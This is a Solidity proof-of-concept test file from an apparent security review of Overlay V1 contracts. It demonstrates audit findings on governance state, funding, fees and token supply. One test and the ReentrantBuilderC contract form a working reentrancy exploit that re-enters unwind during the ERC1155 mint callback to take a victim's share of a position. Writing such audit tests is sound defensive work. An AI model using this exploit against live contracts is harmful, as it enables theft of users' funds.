// SPDX-License-Identifier: MIT
pragma solidity ^0.8.7;

// Reviewer C (state over time). Self-contained: the project pins solc 0.8.7 and the vendored
// forge-std needs >=0.8.13, so this file talks to the cheatcode address through a minimal interface.

import {OverlayTokenNew} from "../../contracts/ovl/OverlayToken.sol";
import {OverlayV1Mothership} from "../../contracts/mothership/OverlayV1Mothership.sol";
import {OverlayV1OVLCollateral} from "../../contracts/collateral/OverlayV1OVLCollateral.sol";
import {OverlayV1UniswapV3Market} from "../../contracts/OverlayV1UniswapV3Market.sol";

interface VmC {
    function warp(uint256) external;
    function prank(address) external;
    function expectRevert(bytes calldata) external;
    function expectRevert() external;
}

/// Minimal Uniswap V3 pool: constant tick and liquidity, cumulative values linear in time.
contract MockUniV3PoolC {
    address public token0;
    address public token1;
    int24 public tick;
    uint128 public liq;

    constructor(address a, address b, uint128 _liq) {
        (token0, token1) = a < b ? (a, b) : (b, a);
        liq = _liq;
    }

    function setTick(int24 t) external { tick = t; }

    function observe(uint32[] calldata secondsAgos) external view returns (
        int56[] memory tc,
        uint160[] memory spl
    ) {
        uint n = secondsAgos.length;
        tc = new int56[](n);
        spl = new uint160[](n);
        for (uint i = 0; i < n; i++) {
            uint t = block.timestamp - secondsAgos[i];
            tc[i] = int56(tick) * int56(int256(t));
            spl[i] = uint160((t << 128) / liq);
        }
    }
}

/// Builds into an ERC1155 position and re-enters unwind from the mint callback,
/// while ERC1155Supply.totalSupply(id) does not yet count the new shares.
contract ReentrantBuilderC {
    OverlayV1OVLCollateral public coll;
    OverlayTokenNew public ovl;
    bool internal armed;

    constructor(OverlayV1OVLCollateral _coll, OverlayTokenNew _ovl) {
        coll = _coll;
        ovl = _ovl;
    }

    function go(address market, uint amount, uint leverage) external returns (uint id) {
        ovl.approve(address(coll), type(uint).max);
        armed = true;
        id = coll.build(market, amount, leverage, true, 0);
        armed = false;
    }

    function onERC1155Received(address, address, uint256 id, uint256 value, bytes calldata)
        external returns (bytes4)
    {
        if (armed && msg.sender == address(coll)) {
            armed = false;
            coll.unwind(id, value);
        }
        return 0xf23a6e61;
    }

    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata)
        external pure returns (bytes4)
    {
        return 0xbc197c81;
    }
}

contract ReviewCTest {
    bool public IS_TEST = true;
    function failed() public pure returns (bool) { return false; }

    VmC internal constant vm = VmC(0x7109709ECfa91a80626fF3989D68f67F5b1DD12D);

    uint internal constant T0 = 1_700_000_000;

    // deploy parameters from scripts/deploy.py and tests/markets/conftest.py
    uint internal constant K = 343454218783234;
    uint internal constant SPREAD = 0.00573e18;
    uint internal constant COMPOUND_PERIOD = 600;
    uint internal constant LAMBDA = 0.6e18;
    uint internal constant STATIC_CAP = 370400e18;
    uint internal constant BRRRR_EXPECTED = 26320e18;
    uint internal constant BRRRR_WINDOW_MACRO = 2592000;
    uint internal constant BRRRR_WINDOW_MICRO = 86400;
    uint internal constant FEE = 0.0015e18;
    uint internal constant FEE_BURN_RATE = 0.5e18;
    uint internal constant MARGIN_BURN_RATE = 0.5e18;
    uint internal constant MARGIN_MAINTENANCE = 0.06e18;
    uint internal constant MARGIN_REWARD_RATE = 0.5e18;
    uint internal constant MAX_LEVERAGE = 100;

    address internal constant ETH = address(0xE7E7);
    address internal constant BASE = address(0xBA5E);

    address internal alice = address(0xA11CE);
    address internal bob = address(0xB0B);
    address internal liquidator = address(0x11D);
    address internal feeTo = address(0xFEE);

    OverlayTokenNew internal ovl;
    OverlayV1Mothership internal mothership;
    OverlayV1UniswapV3Market internal market;
    OverlayV1OVLCollateral internal coll;
    MockUniV3PoolC internal ovlFeed;
    MockUniV3PoolC internal marketFeed;

    function setUp() public {
        vm.warp(T0);

        ovl = new OverlayTokenNew();
        mothership = new OverlayV1Mothership(feeTo, FEE, FEE_BURN_RATE, MARGIN_BURN_RATE);
        mothership.setOVL(address(ovl));
        ovl.grantRole(bytes32(0), address(mothership));

        ovlFeed = new MockUniV3PoolC(address(ovl), ETH, 1e25);
        marketFeed = new MockUniV3PoolC(BASE, ETH, 1e25);

        market = new OverlayV1UniswapV3Market(
            address(mothership),
            address(ovlFeed),
            address(marketFeed),
            ETH,
            ETH,
            1e18,
            3600,
            600,
            5e18
        );

        market.setEverything(
            K,
            SPREAD,
            COMPOUND_PERIOD,
            LAMBDA,
            STATIC_CAP,
            BRRRR_EXPECTED,
            BRRRR_WINDOW_MACRO,
            BRRRR_WINDOW_MICRO
        );

        mothership.initializeMarket(address(market));

        coll = new OverlayV1OVLCollateral("uri", address(mothership));
        coll.setMarketInfo(address(market), MARGIN_MAINTENANCE, MARGIN_REWARD_RATE, MAX_LEVERAGE);
        market.addCollateral(address(coll));
        mothership.initializeCollateral(address(coll));

        ovl.mint(alice, 1_000_000e18);
        ovl.mint(bob, 1_000_000e18);
        vm.prank(alice);
        ovl.approve(address(coll), type(uint).max);
        vm.prank(bob);
        ovl.approve(address(coll), type(uint).max);
    }

    function _build(address who, uint collateral, uint leverage, bool isLong) internal returns (uint id) {
        vm.prank(who);
        id = coll.build(address(market), collateral, leverage, isLong, 0);
    }

    // ---------------------------------------------------------------------------------------------
    // claim C-04: disableCollateral never clears collateralActive, so enableCollateral can never succeed.
    // ---------------------------------------------------------------------------------------------
    function test_C01_disabledCollateralCanNeverBeReenabled() public {
        vm.warp(T0 + 10);
        uint id = _build(alice, 100e18, 1, true);
        uint shares = coll.balanceOf(alice, id);
        require(shares > 0, "no shares");

        mothership.disableCollateral(address(coll));

        // mothership still reports the collateral as active
        require(mothership.collateralActive(address(coll)), "flag was cleared");
        require(!ovl.hasRole(ovl.MINTER_ROLE(), address(coll)), "minter kept");
        require(!ovl.hasRole(ovl.BURNER_ROLE(), address(coll)), "burner kept");

        // the documented way back is closed
        vm.expectRevert(bytes("OVLV1:!disabled"));
        mothership.enableCollateral(address(coll));

        // re-initializing is closed too
        vm.expectRevert(bytes("OVLV1:!!iintialized"));
        mothership.initializeCollateral(address(coll));

        // disable is not idempotent-guarded either: it can be called again
        mothership.disableCollateral(address(coll));

        // the open position cannot be unwound through the mothership's own state machine
        vm.expectRevert(bytes("OVL:!burner"));
        vm.prank(alice);
        coll.unwind(id, shares);
    }

    // ---------------------------------------------------------------------------------------------
    // C-02: the spread is applied when a stored price point is read, so setSpread re-prices the
    // entry of every open position; a healthy position becomes liquidatable with no price move.
    // ---------------------------------------------------------------------------------------------
    function test_C02_setSpreadRepricesOpenPositionsEntry() public {
        vm.warp(T0 + 10);
        uint id = _build(alice, 1000e18, 12, true);
        (,,, uint pricePoint,,,) = coll.positions(id);

        (, uint askBefore,) = market.readPricePoint(pricePoint);

        // healthy under the spread it was opened with
        vm.expectRevert(bytes("OVLV1:!liquidatable"));
        vm.prank(liquidator);
        coll.liquidate(id, liquidator);

        // governor raises the spread for future trades (0.573% -> 1.5%)
        market.setSpread(0.015e18);

        (, uint askAfter,) = market.readPricePoint(pricePoint);
        require(askAfter > askBefore, "entry ask of an existing position did not change");

        // same block, same oracle price: the position is now liquidatable by anyone
        vm.prank(liquidator);
        coll.liquidate(id, liquidator);
        require(ovl.balanceOf(liquidator) > 0, "no reward");
        (,,,, uint oiShares,,) = coll.positions(id);
        require(oiShares == 0, "not liquidated");
    }

    // ---------------------------------------------------------------------------------------------
    // C-03: setPeriods / setK do not settle funding first; elapsed time is re-priced with new params.
    // ---------------------------------------------------------------------------------------------
    function test_C03_setPeriodsAppliesFundingRetroactively() public {
        vm.warp(T0 + 10);
        _build(alice, 1000e18, 1, true);

        // 590 s since the last compounding: under the 600 s period no funding is owed
        vm.warp(T0 + 590);
        uint oiBefore = market.oiLong();
        (uint epochsBefore,) = market.epochs(block.timestamp, market.compounded());
        require(epochsBefore == 0, "epochs already due");

        market.setPeriods(60);

        (uint epochsAfter,) = market.epochs(block.timestamp, market.compounded());
        require(epochsAfter == 9, "expected 9 retroactive epochs");
        uint oiAfter = market.oiLong();
        require(oiAfter < oiBefore, "funding not applied retroactively");

        // and the next update writes it into storage
        market.update();
        require(market.oiLong() == oiAfter, "stored oi differs");
    }

    function test_C03b_setKAppliesFundingRetroactively() public {
        vm.warp(T0 + 10);
        _build(alice, 1000e18, 1, true);

        // two compounding periods elapse without any update
        vm.warp(T0 + 1300);
        uint oiBefore = market.oiLong();

        market.setK(K * 10);

        uint oiAfter = market.oiLong();
        require(oiAfter < oiBefore, "past epochs not re-priced with the new k");
    }

    // ---------------------------------------------------------------------------------------------
    // claim C-05: adjustGlobalParams takes uint16 while fee and feeBurnRate are 1e18 fixed point.
    // ---------------------------------------------------------------------------------------------
    function test_C04_adjustGlobalParamsCannotExpressFee() public {
        require(mothership.fee() == FEE, "setup");

        // governor re-sets the fee to the documented maximum (MAX_FEE = 100 => "1.00%")
        mothership.adjustGlobalParams(mothership.MAX_FEE(), uint16(5000), feeTo);
        require(mothership.fee() == 100, "fee");
        require(mothership.feeBurnRate() == 5000, "burn");

        // even the largest value the type accepts is far below the old 0.15% fee
        require(uint(type(uint16).max) < FEE, "uint16 can express the fee");

        vm.warp(T0 + 10);
        _build(alice, 1000e18, 1, true);
        // 1% of 1000 OVL notional would be 10e18; the protocol books 1e5 wei
        require(coll.fees() == 1000e18 * 100 / 1e18, "fee not truncated");
        require(coll.fees() < 1e6, "fee");
    }

    // ---------------------------------------------------------------------------------------------
    // claim C-07: setOVL leaves collateral and markets on the cached token; disableCollateral then acts on
    // the new token and no longer stops an existing collateral manager.
    // ---------------------------------------------------------------------------------------------
    function test_C05_setOVLMakesDisableCollateralIneffective() public {
        vm.warp(T0 + 10);
        uint id = _build(alice, 100e18, 1, true);
        uint shares = coll.balanceOf(alice, id);

        OverlayTokenNew ovl2 = new OverlayTokenNew();
        ovl2.grantRole(bytes32(0), address(mothership));
        mothership.setOVL(address(ovl2));

        require(address(coll.ovl()) == address(ovl), "collateral not cached");
        require(market.ovl() == address(ovl), "market not cached");

        // governor tries to switch the old manager off
        mothership.disableCollateral(address(coll));

        // the manager still holds mint and burn rights on the token it actually uses
        require(ovl.hasRole(ovl.MINTER_ROLE(), address(coll)), "minter revoked");
        require(ovl.hasRole(ovl.BURNER_ROLE(), address(coll)), "burner revoked");

        // and keeps operating: build and unwind still go through
        uint id2 = _build(bob, 100e18, 1, true);
        require(coll.balanceOf(bob, id2) > 0, "build blocked");
        uint a0 = ovl.balanceOf(alice);
        vm.prank(alice);
        coll.unwind(id, shares);
        require(ovl.balanceOf(alice) > a0, "unwind blocked");
    }

    // ---------------------------------------------------------------------------------------------
    // claim C-01: ERC1155Supply (OZ 4.3.2) increments totalSupply after the receiver callback. A builder
    // that joins the same-block position re-enters unwind with a stale denominator and takes the
    // other holders' share.
    // ---------------------------------------------------------------------------------------------
    function test_C06_reentrantUnwindStealsSameBlockPosition() public {
        vm.warp(T0 + 10);
        uint idV = _build(alice, 100e18, 1, true);

        ReentrantBuilderC att = new ReentrantBuilderC(coll, ovl);
        ovl.mint(address(att), 100e18);
        uint b0 = ovl.balanceOf(address(att));

        uint idA = att.go(address(market), 100e18, 1);
        require(idA == idV, "different position");

        uint b1 = ovl.balanceOf(address(att));
        require(b1 > b0 + 90e18, "attacker did not profit");

        // victim unwinds all shares and gets back almost nothing
        uint sh = coll.balanceOf(alice, idV);
        uint a0 = ovl.balanceOf(alice);
        vm.prank(alice);
        coll.unwind(idV, sh);
        uint got = ovl.balanceOf(alice) - a0;
        require(got < 5e18, "victim not drained");
    }

    // ---------------------------------------------------------------------------------------------
    // claim C-06: transferBurn / transferFromBurn / transferMint move balances but never touch _totalSupply,
    // so totalSupply drifts from the sum of balances with every build, unwind and liquidation.
    // ---------------------------------------------------------------------------------------------
    function test_C07_totalSupplyDriftsOnBurnAndMintPaths() public {
        uint supply0 = ovl.totalSupply();
        require(supply0 == 2_000_000e18, "setup");

        vm.warp(T0 + 10);
        uint id = _build(alice, 1000e18, 1, true);

        uint sumAfterBuild = ovl.balanceOf(alice) + ovl.balanceOf(bob) + ovl.balanceOf(address(coll));
        require(sumAfterBuild < supply0, "impact was not burnt from balances");
        require(ovl.totalSupply() == supply0, "totalSupply moved");

        // unwind at a loss burns again; totalSupply still does not move
        uint shares = coll.balanceOf(alice, id);
        vm.prank(alice);
        coll.unwind(id, shares);
        uint sumAfterUnwind = ovl.balanceOf(alice) + ovl.balanceOf(bob) + ovl.balanceOf(address(coll));
        require(sumAfterUnwind < sumAfterBuild, "nothing burnt on unwind");
        require(ovl.totalSupply() == supply0, "totalSupply moved");
    }
}
